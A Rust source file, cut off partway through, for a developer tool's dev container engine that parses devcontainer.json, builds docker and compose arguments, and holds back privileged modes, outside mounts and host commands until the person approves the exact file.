//! Forge's own dev container engine (PLAN-v4 §6.1): reads the repo's `devcontainer.json` (JSONC) and drives `docker`
//! directly. No Node and no other tool's CLI: Forge builds every docker argument itself, so what was vetted is what
//! runs, word for word.
//!
//! - Plan (`plan`, pure): `image`, or `build` (`dockerfile` / `context` / `args` / `target` / `options`), or
//!   `dockerComposeFile` + `service` (+ `runServices`); `workspaceFolder` / `workspaceMount`; `containerEnv` /
//!   `remoteEnv`; `forwardPorts` / `appPort` (published on 127.0.0.1 only); `mounts`; `runArgs`; `containerUser` /
//!   `remoteUser`; `overrideCommand`; `initializeCommand` (on this computer) and `onCreateCommand`,
//!   `updateContentCommand`, `postCreateCommand`, `postStartCommand` (in the container). `features` are not
//!   supported yet: the plan lists the ones it skipped, and so does the Runner tab and the service's log.
//! - Safety: nothing a file asks for beyond a short list of harmless things runs unless the person allowed this exact
//!   file (`grant_hash`: the JSON plus every file it points at). Forge's data folder is never mounted. An image's own
//!   `devcontainer.metadata` label is never read, so an image can't add privileges or mounts of its own. A compose
//!   file is rendered by `docker compose config` and judged key by key (`vet_compose`); Forge runs the judged copy.
//! - Run (`up`): `docker build` (tag `forge-dc-<project>:<hash>`, reused while the config and Dockerfile are the
//!   same) and `docker run -d --name forge-dc-<project>` kept alive by a sleep loop, or `docker compose -p
//!   forge-dc-<project> up -d`. onCreate / updateContent / postCreate run once per container, postStart once per start
//!   of it (the store remembers which). Services then run through `docker exec` with their env passed by name.

use super::runner::{PortMap, engine_name, env_file_text, forwardable, runner_of, to_container_host};
use super::work_dir;
use crate::containers;
use crate::engine::Engine;
use crate::store::{Project, Service};
use crate::supervisor::{Spec, run_capture};
use serde_json::{Value, json};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Mutex, OnceLock};
use std::time::Duration;

/// Where a devcontainer file is looked for, in order.
pub const DEVCONTAINER_FILES: &[&str] = &[".devcontainer/devcontainer.json", ".devcontainer.json"];
/// Marks a service's processes inside the dev container (killed on stop and before a restart).
pub const DC_MARK: &str = "FORGE_DC_SERVICE";
/// The command for `sh -c 'eval "$FORGE_DC_CMD"'` inside the container (no quoting per OS, never in an argv).
pub const DC_CMD: &str = "FORGE_DC_CMD";
/// What keeps an image's container up when `overrideCommand` is on (the default for an image or Dockerfile): stops
/// at once on `docker stop`.
pub const KEEPALIVE: &str = "trap 'exit 0' TERM INT; while :; do sleep 86400 & wait $!; done";

// the plan ------------------------------------------------------------------------------------------------------------

/// Where the container comes from.
#[derive(Clone, Debug, PartialEq)]
pub enum Source {
    Image(String),
    Build { dockerfile: PathBuf, context: PathBuf, args: Vec<(String, String)>, target: Option<String>, options: Vec<String> },
    Compose { files: Vec<PathBuf>, service: String, run_services: Vec<String> },
}

/// What Forge runs for a devcontainer file, every value already judged.
#[derive(Clone, Debug, PartialEq)]
pub struct Plan {
    pub source: Source,
    pub workspace_folder: String,
    /// The repo's mount (`--mount` text). None for compose: its file mounts what it wants.
    pub workspace_mount: Option<String>,
    pub mounts: Vec<String>,
    /// The kept `runArgs` and `privileged` / `capAdd` / `securityOpt` / `init`, each one `--flag[=value]` word.
    pub run_args: Vec<String>,
    /// Published on 127.0.0.1 only.
    pub ports: Vec<PortMap>,
    /// `forwardPorts` entries like `db:5432`: a port of another compose service.
    pub service_ports: Vec<(String, u16)>,
    pub container_env: BTreeMap<String, String>,
    /// None: unset.
    pub remote_env: BTreeMap<String, Option<String>>,
    pub container_user: String,
    /// `remoteUser`, else `containerUser`; empty: the image's.
    pub remote_user: String,
    pub override_command: bool,
    /// `initializeCommand`, each an argv run on this computer in the repo (only for an allowed file).
    pub initialize: Vec<Vec<String>>,
    /// Once per container, in this order: (key, script).
    pub create: Vec<(String, String)>,
    pub post_start: Option<String>,
    /// What Forge doesn't run (features, ...): shown, never silently dropped.
    pub skipped: Vec<String>,
    /// What needs the person's allowance (the approval card's lines).
    pub wants: Vec<String>,
}

/// What `${...}` in a devcontainer file stands for. `env`: this computer's environment as far as the file may read it;
/// None leaves `${localEnv:...}` as written (a mount with it is then refused).
pub struct Vars<'a> {
    pub repo: &'a Path,
    pub folder: String,
    pub env: Option<EnvLookup<'a>>,
}

/// This computer's environment, as far as a devcontainer file may read it.
pub type EnvLookup<'a> = &'a dyn Fn(&str) -> Option<String>;

fn basename(s: &str) -> String {
    s.trim_end_matches(['/', '\\']).rsplit(['/', '\\']).next().unwrap_or("").to_string()
}

/// Fills `${localWorkspaceFolder}`, `${localWorkspaceFolderBasename}`, `${containerWorkspaceFolder}`,
/// `${containerWorkspaceFolderBasename}` and `${localEnv:NAME[:default]}` (also `${env:...}`); anything else stays.
pub fn subst(s: &str, v: &Vars) -> String {
    let repo = v.repo.to_string_lossy();
    let mut out = String::new();
    let mut rest = s;
    while let Some(i) = rest.find("${") {
        out.push_str(&rest[..i]);
        let after = &rest[i + 2..];
        let Some(end) = after.find('}') else {
            out.push_str(&rest[i..]);
            return out;
        };
        let body = &after[..end];
        let (kind, tail) = body.split_once(':').unwrap_or((body, ""));
        let val = match kind.trim() {
            "localWorkspaceFolder" => Some(repo.to_string()),
            "localWorkspaceFolderBasename" => Some(basename(&repo)),
            "containerWorkspaceFolder" => Some(v.folder.clone()),
            "containerWorkspaceFolderBasename" => Some(basename(&v.folder)),
            k if k.eq_ignore_ascii_case("localenv") || k.eq_ignore_ascii_case("env") => v.env.map(|env| {
                let (name, default) = tail.split_once(':').unwrap_or((tail, ""));
                env(name.trim()).unwrap_or_else(|| default.to_string())
            }),
            _ => None,
        };
        match val {
            Some(x) => out.push_str(&x),
            None => out.push_str(&rest[i..i + 2 + end + 1]),
        }
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    out
}

fn subst_value(x: &Value, v: &Vars) -> Value {
    match x {
        Value::String(s) => Value::String(subst(s, v)),
        Value::Array(a) => Value::Array(a.iter().map(|y| subst_value(y, v)).collect()),
        Value::Object(m) => Value::Object(m.iter().map(|(k, y)| (k.clone(), subst_value(y, v))).collect()),
        o => o.clone(),
    }
}

/// A lifecycle command as one `sh` script: a string runs in a shell, an array is one program and its arguments (each
/// quoted, so no shell reads them), an object runs its named commands side by side and fails when one does.
/// None: nothing to run.
pub fn lifecycle_script(v: &Value) -> Option<String> {
    match v {
        Value::String(s) if !s.trim().is_empty() => Some(s.clone()),
        Value::Array(a) if !a.is_empty() => a.iter().map(|x| x.as_str().map(sq)).collect::<Option<Vec<_>>>().map(|w| w.join(" ")),
        Value::Object(m) => {
            let parts: Vec<String> = m.values().filter_map(lifecycle_script).collect();
            if parts.len() < 2 {
                return parts.into_iter().next();
            }
            let mut s = String::from("rc=0");
            for (i, p) in parts.iter().enumerate() {
                s.push_str(&format!("; ( {p}\n) & p{i}=$!"));
            }
            for i in 0..parts.len() {
                s.push_str(&format!("; wait $p{i} || rc=1"));
            }
            s.push_str("; [ $rc = 0 ]");
            Some(s)
        }
        _ => None,
    }
}

/// `initializeCommand` as argvs for this computer: a string through the shell (`sh -c`, `cmd /C`), an array as one
/// program, an object's commands one after another.
pub fn host_commands(v: &Value, windows: bool) -> Vec<Vec<String>> {
    match v {
        Value::String(s) if !s.trim().is_empty() => {
            let sh: [&str; 2] = if windows { ["cmd", "/C"] } else { ["sh", "-c"] };
            vec![vec![sh[0].into(), sh[1].into(), s.clone()]]
        }
        Value::Array(a) if !a.is_empty() => a.iter().map(|x| x.as_str().map(String::from)).collect::<Option<Vec<_>>>().into_iter().collect(),
        Value::Object(m) => m.values().flat_map(|x| host_commands(x, windows)).collect(),
        _ => vec![],
    }
}

/// A `remoteEnv` value for `sh`: the text quoted whole, `${containerEnv:NAME}` read inside the container.
fn sh_value(v: &str) -> String {
    const K: &str = "${containerEnv:";
    let mut out = String::new();
    let mut lit = String::new();
    let mut rest = v;
    while let Some(i) = rest.find(K) {
        let after = &rest[i + K.len()..];
        let end = after.find('}');
        let name = end.map(|e| after[..e].split(':').next().unwrap_or("")).unwrap_or("");
        match end {
            Some(e) if crate::vault::valid_name(name) => {
                lit.push_str(&rest[..i]);
                if !lit.is_empty() {
                    out.push_str(&sq(&std::mem::take(&mut lit)));
                }
                out.push_str(&format!("\"${{{name}}}\""));
                rest = &after[e + 1..];
            }
            _ => {
                lit.push_str(&rest[..i + K.len()]);
                rest = after;
            }
        }
    }
    lit.push_str(rest);
    if !lit.is_empty() || out.is_empty() {
        out.push_str(&sq(&lit));
    }
    out
}

/// `remoteEnv` as `sh` lines ahead of a command (values never reach an argv).
pub fn env_script(env: &BTreeMap<String, Option<String>>) -> String {
    env.iter()
        .map(|(k, v)| match v {
            Some(v) => format!("export {k}={}; ", sh_value(v)),
            None => format!("unset {k}; "),
        })
        .collect()
}

fn port_num(v: &Value) -> Option<u16> {
    match v {
        Value::Number(n) => n.as_u64().and_then(|n| u16::try_from(n).ok()),
        Value::String(s) => s.trim().parse().ok(),
        _ => None,
    }
    .filter(|p| *p > 0)
}

/// `appPort`: `3000`, `"3000"`, `"8080:80"`, `"127.0.0.1:8080:80"` (the address is always Forge's), or a list.
fn app_ports(v: &Value, out: &mut Vec<PortMap>, skipped: &mut Vec<String>) {
    match v {
        Value::Array(a) => a.iter().for_each(|x| app_ports(x, out, skipped)),
        Value::String(s) if s.contains(':') => {
            let parts: Vec<&str> = s.split(':').collect();
            let n = |x: &str| x.trim().parse::<u16>().ok().filter(|p| *p > 0);
            match (n(parts[parts.len() - 2]), n(parts[parts.len() - 1])) {
                (Some(h), Some(c)) => out.push(PortMap { host: h, container: c }),
                _ => skipped.push(format!("appPort {s} (not a port)")),
            }
        }
        x => match port_num(x) {
            Some(p) => out.push(PortMap { host: p, container: p }),
            None => skipped.push(format!("appPort {x} (not a port)")),
        },
    }
}

/// A build or compose path: resolved, or why it can't be used without (or at all).
fn path_in(s: &str, what: &str, cx: &Cx, allowed: bool, w: &mut Vec<String>) -> Result<PathBuf, String> {
    match build_path(&json!(s), cx) {
        Err(()) => Err(format!("the {what} {s} can't be used (a variable in it, or Forge's own data folder)")),
        Ok(Some(why)) => {
            w.push(why.clone());
            if allowed { Ok(resolve(&cx.base.join(s)).unwrap_or_else(|| cx.base.join(s))) } else { Err(format!("{why}: the person allows this file first")) }
        }
        Ok(None) => Ok(resolve(&cx.base.join(s)).unwrap_or_else(|| cx.base.join(s))),
    }
}

fn user_of(o: &serde_json::Map<String, Value>, k: &str) -> Result<String, String> {
    let u = o.get(k).and_then(|v| v.as_str()).unwrap_or("").trim().to_string();
    if u.is_empty() || (!u.starts_with('-') && u.chars().all(|c| c.is_ascii_alphanumeric() || "_.-:".contains(c))) {
        Ok(u)
    } else {
        Err(format!("{k} {u} is not a user name"))
    }
}

/// The plan for a devcontainer file and what it asks for beyond the short list (`wants`, the same either way).
/// `ports`: the project's service ports, published on 127.0.0.1 like `forwardPorts`. `allowed`: the person allowed
/// this exact file; otherwise what needs that is left out (or, when the container can't do without it, an error).
/// `env`: this computer's environment for `${localEnv:...}` (Forge passes only what the file may read).
pub fn plan(config: &Value, ports: &[u16], cx: &Cx, allowed: bool, env: &dyn Fn(&str) -> Option<String>) -> Result<Plan, String> {
    let o = config.as_object().ok_or("devcontainer.json is not an object")?;
    let mut w: Vec<String> = vec![];
    let mut skipped: Vec<String> = vec![];
    let compose = o.contains_key("dockerComposeFile");
    let repo = cx.repo.to_string_lossy().into_owned();
    let bare = Vars { repo: &cx.repo, folder: String::new(), env: None };
    let folder = match o.get("workspaceFolder").and_then(|v| v.as_str()) {
        Some(f) => subst(f, &bare),
        None if compose => "/".into(),
        None => format!("/workspaces/{}", basename(&repo)),
    };
    if !folder.starts_with('/') || !clean(&folder) || folder.contains("${") {
        return Err(format!("workspaceFolder {folder} is not an absolute folder Forge can use (no comma, quote or variable)"));
    }
    let vars = Vars { repo: &cx.repo, folder: folder.clone(), env: Some(env) };
    let wsv = Vars { repo: &cx.repo, folder: folder.clone(), env: None };

    let source = if compose {
        let files: Vec<&str> = match &o["dockerComposeFile"] {
            Value::String(s) => vec![s.as_str()],
            Value::Array(a) => a.iter().filter_map(|x| x.as_str()).collect(),
            _ => vec![],
        };
        if files.is_empty() {
            return Err("dockerComposeFile names no file".into());
        }
        let files = files.into_iter().map(|f| path_in(f, "compose file", cx, allowed, &mut w)).collect::<Result<Vec<_>, _>>()?;
        let service = o.get("service").and_then(|v| v.as_str()).filter(|s| !s.is_empty()).ok_or("a compose devcontainer names its service (\"service\")")?.to_string();
        let run_services = o.get("runServices").and_then(|v| v.as_array()).map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
        Source::Compose { files, service, run_services }
    } else if let Some(i) = o.get("image").and_then(|v| v.as_str()) {
        let i = i.trim();
        if i.is_empty() || i.starts_with('-') || i.contains(char::is_whitespace) {
            return Err(format!("image {i} is not an image name"));
        }
        Source::Image(i.into())
    } else {
        let b = o.get("build").and_then(|v| v.as_object());
        let get = |k: &str| b.and_then(|b| b.get(k)).or_else(|| o.get(k)).and_then(|v| v.as_str());
        let df = get("dockerfile").or_else(|| get("dockerFile")).ok_or("devcontainer.json names no image, Dockerfile or compose file")?;
        let dockerfile = path_in(df, "Dockerfile", cx, allowed, &mut w)?;
        let context = path_in(get("context").unwrap_or("."), "build folder", cx, allowed, &mut w)?;
        let mut args = vec![];
        for (k, v) in b.and_then(|b| b.get("args")).and_then(|v| v.as_object()).into_iter().flatten() {
            if k.is_empty() || k.contains(['=', '\n']) || k.starts_with('-') {
                skipped.push(format!("build arg {k} (not a name)"));
                continue;
            }
            args.push((k.clone(), subst(v.as_str().unwrap_or(""), &vars)));
        }
        let target = b.and_then(|b| b.get("target")).and_then(|v| v.as_str()).filter(|t| !t.is_empty()).map(String::from);
        let mut options = vec![];
        if let Some(opts) = b.and_then(|b| b.get("options")).filter(|v| !v.is_null() && v.as_array().is_none_or(|a| !a.is_empty())) {
            w.push(format!("extra docker build flags (build.options): {opts}"));
            if allowed {
                options = opts.as_array().map(|a| a.iter().filter_map(|x| x.as_str().map(String::from)).collect()).unwrap_or_default();
            }
        }
        Source::Build { dockerfile, context, args, target, options }
    };

    let mut workspace_mount = None;
    if !compose {
        if let Some(wm) = o.get("workspaceMount").filter(|v| !v.is_null())
            && let Some((s, why)) = mount_of(mnt_of(&subst_value(wm, &wsv)), cx)
        {
            match why {
                Some(why) => {
                    w.push(format!("{why} (as its workspace)"));
                    if allowed {
                        workspace_mount = Some(s);
                    }
                }
                None => workspace_mount = Some(s),
            }
        }
        if workspace_mount.is_none() {
            if !clean(&repo) {
                return Err("the project's folder has a comma or quote in its path, which a container mount can't take: rename the folder".into());
            }
            if cx.touches_data(&cx.repo_real) {
                return Err("the project is, or holds, Forge's own data folder: that is never mounted into a container".into());
            }
            workspace_mount = Some(format!("type=bind,source={},target={folder}", cx.repo_real.display()));
        }
    }
    let mut mounts = vec![];
    for m in o.get("mounts").and_then(|v| v.as_array()).into_iter().flatten() {
        if let Some((s, why)) = mount_of(mnt_of(&subst_value(m, &wsv)), cx) {
            match why {
                Some(why) => {
                    w.push(why);
                    if allowed {
                        mounts.push(s);
                    }
                }
                None => mounts.push(s),
            }
        }
    }

    let mut run_args: Vec<String> = vec![];
    if compose {
        if run_args_of(o).iter().any(|a| !a.is_empty()) {
            skipped.push("runArgs (a compose devcontainer takes its container settings from the compose file)".into());
        }
    } else {
        // Forge names the container itself.
        run_args = compose_run_args(o, cx, allowed, &mut w).into_iter().filter(|a| !a.starts_with("--name=")).collect();
    }
    if o.get("privileged").and_then(|v| v.as_bool()) == Some(true) {
        w.push("privileged mode (full access to this computer's devices)".into());
        if allowed {
            run_args.push("--privileged".into());
        }
    }
    for (k, flag, what) in [("capAdd", "--cap-add", "extra Linux capabilities"), ("securityOpt", "--security-opt", "relaxed security options")] {
        let vals: Vec<&str> = o.get(k).and_then(|v| v.as_array()).map(|a| a.iter().filter_map(|x| x.as_str()).collect()).unwrap_or_default();
        if !vals.is_empty() {
            w.push(format!("{what}: {}", vals.join(", ")));
            if allowed {
                run_args.extend(vals.iter().map(|x| format!("{flag}={x}")));
            }
        }
    }
    if o.get("init").and_then(|v| v.as_bool()) == Some(true) {
        run_args.push("--init".into());
    }

    let mut pm: Vec<PortMap> = ports.iter().map(|&p| PortMap { host: p, container: p }).collect();
    let mut service_ports = vec![];
    for v in o.get("forwardPorts").and_then(|v| v.as_array()).into_iter().flatten() {
        if let Some(p) = port_num(v) {
            pm.push(PortMap { host: p, container: p });
            continue;
        }
        match v.as_str().and_then(|s| s.split_once(':')) {
            Some((svc, n)) if compose && !svc.is_empty() && n.parse::<u16>().is_ok_and(|n| n > 0) => service_ports.push((svc.to_string(), n.parse().unwrap())),
            _ => skipped.push(format!("forwardPorts {v} (not a port of this container)")),
        }
    }
    if let Some(a) = o.get("appPort") {
        app_ports(a, &mut pm, &mut skipped);
    }
    let mut seen = std::collections::HashSet::new();
    pm.retain(|p| seen.insert(p.host));

    let mut container_env = BTreeMap::new();
    for (k, v) in o.get("containerEnv").and_then(|v| v.as_object()).into_iter().flatten() {
        match v.as_str() {
            Some(v) if crate::vault::valid_name(k) => {
                container_env.insert(k.clone(), subst(v, &vars));
            }
            _ => skipped.push(format!("containerEnv {k} (a name and a text value)")),
        }
    }
    let mut remote_env = BTreeMap::new();
    for (k, v) in o.get("remoteEnv").and_then(|v| v.as_object()).into_iter().flatten() {
        match v {
            Value::String(s) if crate::vault::valid_name(k) => {
                remote_env.insert(k.clone(), Some(subst(s, &vars)));
            }
            Value::Null if crate::vault::valid_name(k) => {
                remote_env.insert(k.clone(), None);
            }
            _ => skipped.push(format!("remoteEnv {k} (a name and a text value)")),
        }
    }
    let container_user = user_of(o, "containerUser")?;
    let remote_user = Some(user_of(o, "remoteUser")?).filter(|u| !u.is_empty()).unwrap_or_else(|| container_user.clone());

    let mut initialize = vec![];
    if let Some(cmd) = o.get("initializeCommand").filter(|v| !v.is_null()) {
        let t = cmd.as_str().map(String::from).unwrap_or_else(|| cmd.to_string());
        w.push(format!("runs a command on this computer first (initializeCommand): {t}"));
        if allowed {
            initialize = host_commands(&subst_value(cmd, &vars), cfg!(windows));
        }
    }
    let script = |k: &str| o.get(k).map(|v| subst_value(v, &vars)).as_ref().and_then(lifecycle_script);
    let create = ["onCreateCommand", "updateContentCommand", "postCreateCommand"].iter().filter_map(|k| script(k).map(|s| (k.to_string(), s))).collect();
    let post_start = script("postStartCommand");
    if o.get("postAttachCommand").is_some_and(|v| !v.is_null()) {
        skipped.push("postAttachCommand (nothing attaches to a Forge dev container)".into());
    }
    for k in o.get("features").and_then(|v| v.as_object()).into_iter().flatten().map(|f| f.0) {
        skipped.push(format!("feature {k} (features are not supported yet: install it in the Dockerfile)"));
    }
    // `${localEnv:NAME}`: a name beyond the short list is read only once the person allowed this file.
    let names: Vec<String> = local_env_names(config).into_iter().filter(|n| !base_env(n)).collect();
    if !names.is_empty() {
        w.push(format!("reads variables from this computer's environment into the container: {}", names.join(", ")));
    }
    w.dedup();
    Ok(Plan {
        source,
        workspace_folder: folder,
        workspace_mount,
        mounts,
        run_args,
        ports: pm,
        service_ports,
        container_env,
        remote_env,
        container_user,
        remote_user,
        override_command: o.get("overrideCommand").and_then(|v| v.as_bool()).unwrap_or(!compose),
        initialize,
        create,
        post_start,
        skipped,
        wants: w,
    })
}

// docker arguments ----------------------------------------------------------------------------------------------------

/// The container's (and compose project's) name: `forge-dc-<project>` in the letters docker takes.
pub fn dc_name(project: &str) -> String {
    let slug: String = project.to_lowercase().chars().map(|c| if c.is_ascii_alphanumeric() || c == '_' || c == '-' { c } else { '-' }).collect();
    format!("forge-dc-{slug}")
}

/// `docker build` for a Dockerfile devcontainer (argv, no shell).
pub fn build_args(src: &Source, tag: &str) -> Vec<String> {
    let Source::Build { dockerfile, context, args, target, options } = src else { return vec![] };
    let mut a: Vec<String> = vec!["build".into(), "-f".into(), dockerfile.to_string_lossy().into_owned(), "-t".into(), tag.into(), "--label".into(), "forge.devcontainer=1".into()];
    for (k, v) in args {
        a.extend(["--build-arg".into(), format!("{k}={v}")]);
    }
    if let Some(t) = target {
        a.extend(["--target".into(), t.clone()]);
    }
    a.extend(options.iter().cloned());
    a.push(context.to_string_lossy().into_owned());
    a
}

/// `docker run` for an image or Dockerfile devcontainer (argv, no shell). `config`: the label that says which plan
/// made it (a changed plan makes a new container). `containerEnv` comes from `env_file`, never the argv.
pub fn run_args(plan: &Plan, project: &str, image: &str, config: &str, env_file: Option<&Path>) -> Vec<String> {
    let mut a: Vec<String> = vec!["run".into(), "-d".into(), "--name".into(), dc_name(project), "--label".into(), format!("forge.project={project}"), "--label".into(), format!("forge.devcontainer={config}")];
    a.push("--add-host=host.docker.internal:host-gateway".into());
    for p in &plan.ports {
        a.extend(["-p".into(), format!("127.0.0.1:{}:{}", p.host, p.container)]);
    }
    for m in plan.workspace_mount.iter().chain(&plan.mounts) {
        a.extend(["--mount".into(), m.clone()]);
    }
    a.extend(["-w".into(), plan.workspace_folder.clone()]);
    if !plan.container_user.is_empty() {
        a.extend(["-u".into(), plan.container_user.clone()]);
    }
    if let Some(f) = env_file {
        a.extend(["--env-file".into(), f.to_string_lossy().into_owned()]);
    }
    a.extend(plan.run_args.iter().cloned());
    if plan.override_command {
        a.extend(["--entrypoint".into(), "sh".into(), image.into(), "-c".into(), KEEPALIVE.into()]);
    } else {
        a.push(image.into());
    }
    a
}

/// `docker exec` for a lifecycle command: the script comes from `FORGE_DC_CMD` in docker's own environment.
pub fn exec_args(plan: &Plan, id: &str) -> Vec<String> {
    let mut a: Vec<String> = vec!["exec".into(), "-e".into(), DC_CMD.into()];
    if !plan.remote_user.is_empty() {
        a.extend(["-u".into(), plan.remote_user.clone()]);
    }
    a.extend(["-w".into(), plan.workspace_folder.clone(), id.into(), "sh".into(), "-c".into(), format!("eval \"${DC_CMD}\"")]);
    a
}

// compose -------------------------------------------------------------------------------------------------------------

/// Service keys a compose devcontainer may use without asking: what a plain app container needs. Anything else
/// (`privileged`, `cap_add`, `devices`, `pid`, `security_opt`, `volumes_from`, ...) is listed for the card.
const COMPOSE_SAFE: &[&str] = &[
    "image", "build", "command", "entrypoint", "environment", "env_file", "ports", "expose", "volumes", "working_dir", "user", "depends_on", "healthcheck", "restart", "networks", "labels", "hostname",
    "domainname", "stdin_open", "tty", "init", "extra_hosts", "shm_size", "mem_limit", "mem_reservation", "memswap_limit", "cpus", "cpu_shares", "platform", "profiles", "pull_policy", "stop_signal",
    "stop_grace_period", "tmpfs", "ulimits", "logging", "container_name", "links", "scale", "attach", "read_only", "secrets", "configs", "dns", "dns_search", "annotations", "develop", "deploy",
    "network_mode", "x-forge",
];
const BUILD_SAFE: &[&str] = &["context", "dockerfile", "dockerfile_inline", "args", "target", "cache_from", "labels", "platforms", "tags", "pull", "no_cache", "shm_size"];

fn compose_volume(v: &Value) -> Option<Mnt> {
    let o = v.as_object()?;
    let s = |k: &str| o.get(k).and_then(|x| x.as_str()).unwrap_or("").to_string();
    Some(Mnt { ty: s("type"), src: s("source"), dst: s("target"), ro: o.get("read_only").and_then(|x| x.as_bool()) == Some(true), extra: vec![] })
}

/// A compose config as `docker compose config --format json` rendered it, judged like the devcontainer file: the
/// copy Forge runs, what needs the person's allowance, and what was left out. The main service gets Forge's label,
/// `host.docker.internal`, the file's `containerEnv`, `mounts`, ports (127.0.0.1), user, privileges and keep-alive.
pub fn vet_compose(cfg: &Value, plan: &Plan, project: &str, cx: &Cx, allowed: bool) -> Result<(Value, Vec<String>, Vec<String>), String> {
    let Source::Compose { service: main, .. } = &plan.source else { return Err("not a compose devcontainer".into()) };
    let mut c = cfg.clone();
    let (mut w, mut skipped) = (vec![], vec![]);
    let services = c.get_mut("services").and_then(|v| v.as_object_mut()).ok_or("the compose file has no services")?;
    if !services.contains_key(main) {
        return Err(format!("the compose file has no service {main}"));
    }
    for (name, svc) in services.iter_mut() {
        let Some(s) = svc.as_object_mut() else { continue };
        let keys: Vec<String> = s.keys().cloned().collect();
        for k in keys {
            let v = &s[&k];
            let risky = match k.as_str() {
                "network_mode" => v.as_str().is_some_and(|m| m == "host"),
                "deploy" => v.to_string().contains("devices"),
                k => !COMPOSE_SAFE.contains(&k) && !k.starts_with("x-"),
            };
            if risky {
                w.push(format!("compose service {name}: {k} {}", if v.is_string() || v.is_boolean() { v.to_string() } else { String::new() }).trim_end().to_string());
                if !allowed {
                    s.remove(&k);
                }
            }
        }
        if let Some(b) = s.get_mut("build").and_then(|v| v.as_object_mut()) {
            for k in b.keys().cloned().collect::<Vec<_>>() {
                if !BUILD_SAFE.contains(&k.as_str()) {
                    w.push(format!("compose service {name}: build {k}"));
                    if !allowed {
                        b.remove(&k);
                    }
                }
            }
            for k in ["context", "dockerfile"] {
                let Some(p) = b.get(k).and_then(|v| v.as_str()).filter(|p| !p.contains("://")) else { continue };
                let full = if k == "dockerfile" { b.get("context").and_then(|v| v.as_str()).map(|c| Path::new(c).join(p)).unwrap_or_else(|| PathBuf::from(p)) } else { PathBuf::from(p) };
                let Some(real) = resolve(&full).filter(|r| !cx.touches_data(r)) else { return Err(format!("compose service {name}: build {k} {p} can't be used")) };
                if !cx.inside_repo(&real) {
                    w.push(format!("compose service {name}: builds with a file or folder outside this project: {}", real.display()));
                }
            }
        }
        if let Some(vols) = s.get_mut("volumes").and_then(|v| v.as_array_mut()) {
            let mut kept = vec![];
            for v in vols.drain(..) {
                let extra: Vec<String> = v.as_object().map(|o| o.keys().filter(|k| !["type", "source", "target", "read_only", "bind", "volume", "tmpfs", "consistency"].contains(&k.as_str())).cloned().collect()).unwrap_or_default();
                let bind_extra = v.get("bind").and_then(|b| b.as_object()).is_some_and(|b| b.keys().any(|k| !["create_host_path", "selinux"].contains(&k.as_str())));
                match mount_of(compose_volume(&v), cx) {
                    None => skipped.push(format!("compose service {name}: volume {} (never mounted)", v.get("source").and_then(|x| x.as_str()).unwrap_or("?"))),
                    Some((text, why)) => {
                        let why = why.or_else(|| (!extra.is_empty() || bind_extra).then(|| format!("volume options: {}", extra.join(", "))));
                        if let Some(why) = &why {
                            w.push(format!("compose service {name}: {why}"));
                        }
                        if allowed || why.is_none() {
                            let mut v = v;
                            // The folder as judged (symlinks resolved), not as written.
                            if let (Some(m), Some(o)) = (mnt_from_text(&text), v.as_object_mut())
                                && m.ty == "bind"
                            {
                                o.insert("source".into(), json!(m.src));
                            }
                            kept.push(v);
                        }
                    }
                }
            }
            *vols = kept;
        }
        // Published ports: on 127.0.0.1, whatever the file says.
        if let Some(ps) = s.get_mut("ports").and_then(|v| v.as_array_mut()) {
            ps.retain(|p| p.is_object());
            for p in ps.iter_mut() {
                if p.get("published").is_some_and(|x| !x.is_null() && x != "") {
                    p["host_ip"] = json!("127.0.0.1");
                }
            }
        }
    }
    for kind in ["secrets", "configs"] {
        for (n, d) in c.get_mut(kind).and_then(|v| v.as_object_mut()).into_iter().flatten() {
            let Some(f) = d.get("file").and_then(|v| v.as_str()) else { continue };
            let real = resolve(Path::new(f)).filter(|r| !cx.touches_data(r)).ok_or_else(|| format!("compose {kind} {n}: {f} can't be used"))?;
            if !cx.inside_repo(&real) {
                w.push(format!("compose {kind} {n}: reads a file of this computer: {}", real.display()));
            }
        }
    }
    for (n, d) in c.get_mut("volumes").and_then(|v| v.as_object_mut()).into_iter().flatten() {
        // A named volume bound to a host folder (`driver_opts: {device: /}`): never.
        if let Some(o) = d.as_object_mut()
            && (o.remove("driver_opts").is_some() || o.get("driver").and_then(|x| x.as_str()).is_some_and(|x| x != "local"))
        {
            o.remove("driver");
            skipped.push(format!("compose volume {n}: driver options (a plain volume instead)"));
        }
    }
    for (n, d) in c.get("networks").and_then(|v| v.as_object()).into_iter().flatten() {
        if d.get("driver").and_then(|x| x.as_str()).is_some_and(|x| x == "host") {
            w.push(format!("compose network {n}: the host's network"));
        }
    }

    let svcs = c["services"].as_object_mut().unwrap();
    for (svc, port) in &plan.service_ports {
        match svcs.get_mut(svc).and_then(|s| s.as_object_mut()) {
            Some(s) => push_port(s, PortMap { host: *port, container: *port }),
            None => skipped.push(format!("forwardPorts {svc}:{port} (no such compose service)")),
        }
    }
    let s = svcs.get_mut(main).and_then(|v| v.as_object_mut()).ok_or("the main compose service is not an object")?;
    let labels = s.entry("labels").or_insert_with(|| json!({}));
    if let Some(l) = labels.as_object_mut() {
        l.insert("forge.project".into(), json!(project));
    } else if let Some(l) = labels.as_array_mut() {
        l.push(json!(format!("forge.project={project}")));
    }
    if !s.contains_key("network_mode") {
        match s.entry("extra_hosts").or_insert_with(|| json!([])) {
            Value::Array(a) => a.push(json!("host.docker.internal:host-gateway")),
            Value::Object(m) => {
                m.insert("host.docker.internal".into(), json!("host-gateway"));
            }
            _ => {}
        }
        for p in &plan.ports {
            push_port(s, *p);
        }
    }
    if !plan.container_env.is_empty() {
        let env = s.entry("environment").or_insert_with(|| json!({}));
        if !env.is_object() {
            *env = json!({});
        }
        for (k, v) in &plan.container_env {
            env[k] = json!(v);
        }
    }
    for m in plan.mounts.iter().filter_map(|m| mnt_from_text(m)) {
        let mut v = json!({"type": m.ty, "target": m.dst});
        if !m.src.is_empty() {
            v["source"] = json!(m.src);
        }
        if m.ro {
            v["read_only"] = json!(true);
        }
        match s.entry("volumes").or_insert_with(|| json!([])) {
            Value::Array(a) => a.push(v),
            x => *x = json!([v]),
        }
    }
    if !plan.container_user.is_empty() {
        s.insert("user".into(), json!(plan.container_user));
    }
    for a in &plan.run_args {
        let (flag, val) = a.split_once('=').unwrap_or((a.as_str(), ""));
        match flag {
            "--privileged" => {
                s.insert("privileged".into(), json!(true));
            }
            "--init" => {
                s.insert("init".into(), json!(true));
            }
            "--cap-add" | "--security-opt" => {
                let k = if flag == "--cap-add" { "cap_add" } else { "security_opt" };
